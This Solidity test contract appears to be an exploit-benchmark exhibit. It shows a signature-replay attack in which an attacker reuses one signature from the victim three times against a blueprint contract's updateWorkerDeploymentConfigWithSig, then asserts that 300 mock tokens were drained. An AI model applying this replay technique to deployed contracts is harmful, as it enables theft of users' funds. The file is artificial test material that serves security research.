// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_112_L02_r1 is ExhibitHarness {
    address alice;
    uint256 alicePk = 0xA11CE;
    address bob = address(0xB0B);
    bytes32 reqId;
    string constant CONFIG = "config-v1";
    string constant SERVER = "app.crestal.network";

    function exploit() internal override {
        alice = vm.addr(alicePk);
        _victim(alice);
        _attacker(bob);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_victim_signature", 1);

        _setupPayment();
        _setupAliceAgent();

        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, CONFIG, SERVER);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(alicePk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        uint256 beforeBal = mockToken.balanceOf(alice);

        vm.startPrank(bob);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, reqId, CONFIG, sig);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, reqId, CONFIG, sig);
        blueprint.updateWorkerDeploymentConfigWithSig(address(mockToken), projectId, reqId, CONFIG, sig);
        vm.stopPrank();

        uint256 afterBal = mockToken.balanceOf(alice);
        assertEq(beforeBal - afterBal, 300e18, "replay did not drain victim");
    }

    function _setupPayment() internal {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);
    }

    function _setupAliceAgent() internal {
        mockToken.mint(alice, 1000e18);
        vm.prank(alice);
        mockToken.approve(address(blueprint), type(uint256).max);

        string memory base64Proposal = "proposal";
        string memory serverURL = "https://example.com";
        bytes32 digest = blueprint.getRequestDeploymentDigest(projectId, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(alicePk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        reqId = blueprint.createAgentWithTokenWithSig(
            projectId, base64Proposal, workerAddress, serverURL, address(mockToken), sig
        );
    }
}
